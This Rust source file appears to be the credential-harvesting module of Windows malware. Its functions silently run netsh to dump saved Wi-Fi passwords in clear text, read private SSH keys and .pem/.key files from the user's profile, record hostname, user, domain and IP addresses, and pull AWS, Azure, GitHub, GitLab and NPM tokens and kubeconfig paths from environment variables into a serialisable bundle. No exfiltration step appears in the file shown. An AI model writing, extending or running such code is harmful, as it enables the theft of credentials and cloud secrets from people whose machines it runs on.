use crate::utils::win32;
use serde::Serialize;

#[derive(Serialize)]
pub struct HarvestData {
    pub wifi: Vec<WifiCred>,
    pub ssh_keys: Vec<SshKeyInfo>,
    pub system: SystemInfo,
    pub env_secrets: Vec<(String, String)>,
}

#[derive(Serialize)]
pub struct WifiCred {
    pub ssid: String,
    pub password: String,
}
#[derive(Serialize)]
pub struct SshKeyInfo {
    pub path: String,
    pub content: String,
}
#[derive(Serialize)]
pub struct SystemInfo {
    pub hostname: String,
    pub user: String,
    pub domain: String,
    pub os: String,
    pub ips: Vec<String>,
}

pub fn harvest_all() -> HarvestData {
    HarvestData {
        wifi: dump_wifi(),
        ssh_keys: collect_ssh(),
        system: sys_info(),
        env_secrets: secret_env_vars(),
    }
}

fn dump_wifi() -> Vec<WifiCred> {
    let mut creds = Vec::new();
    let output = win32::run_hidden("netsh", &["wlan", "show", "profiles"])
        .unwrap_or_default();
    for line in output.lines() {
        if let Some(pos) = line.find(':') {
            if line.contains("User Profile") {
                let ssid = line[pos + 1..].trim().to_string();
                let detail = win32::run_hidden(
                    "netsh",
                    &["wlan", "show", "profile", &ssid, "key=clear"],
                )
                .unwrap_or_default();
                let mut pw = String::new();
                for dl in detail.lines() {
                    if dl.contains("Key Content") {
                        if let Some(p) = dl.find(':') {
                            pw = dl[p + 1..].trim().to_string();
                        }
                    }
                }
                creds.push(WifiCred {
                    ssid,
                    password: pw,
                });
            }
        }
    }
    creds
}

fn collect_ssh() -> Vec<SshKeyInfo> {
    let mut keys = Vec::new();
    let dir = format!(
        "{}\\.ssh",
        std::env::var("USERPROFILE").unwrap_or_default()
    );
    if let Ok(entries) = std::fs::read_dir(&dir) {
        for e in entries.flatten() {
            let p = e.path();
            if p.is_file() {
                let name = p
                    .file_name()
                    .unwrap_or_default()
                    .to_string_lossy()
                    .to_string();
                let targets = [
                    "id_rsa",
                    "id_ed25519",
                    "id_ecdsa",
                    "config",
                    "known_hosts",
                ];
                if targets.iter().any(|t| name == *t)
                    || name.ends_with(".pem")
                    || name.ends_with(".key")
                {
                    if let Ok(c) = std::fs::read_to_string(&p) {
                        keys.push(SshKeyInfo {
                            path: p.to_string_lossy().to_string(),
                            content: c,
                        });
                    }
                }
            }
        }
    }
    keys
}

fn sys_info() -> SystemInfo {
    let ipo = win32::run_hidden("ipconfig", &[]).unwrap_or_default();
    let mut ips = Vec::new();
    for l in ipo.lines() {
        if l.contains("IPv4") {
            if let Some(p) = l.find(':') {
                ips.push(l[p + 1..].trim().into());
            }
        }
    }
    SystemInfo {
        hostname: std::env::var("COMPUTERNAME").unwrap_or_default(),
        user: std::env::var("USERNAME").unwrap_or_default(),
        domain: std::env::var("USERDOMAIN").unwrap_or_default(),
        os: std::env::var("OS").unwrap_or_default(),
        ips,
    }
}

fn secret_env_vars() -> Vec<(String, String)> {
    let keys = [
        "AWS_ACCESS_KEY_ID",
        "AWS_SECRET_ACCESS_KEY",
        "AWS_SESSION_TOKEN",
        "AZURE_CLIENT_SECRET",
        "GITHUB_TOKEN",
        "GITLAB_TOKEN",
        "NPM_TOKEN",
        "GOOGLE_APPLICATION_CREDENTIALS",
        "KUBECONFIG",
    ];
    keys.iter()
        .filter_map(|k| std::env::var(k).ok().map(|v| (k.to_string(), v)))
        .collect()
}
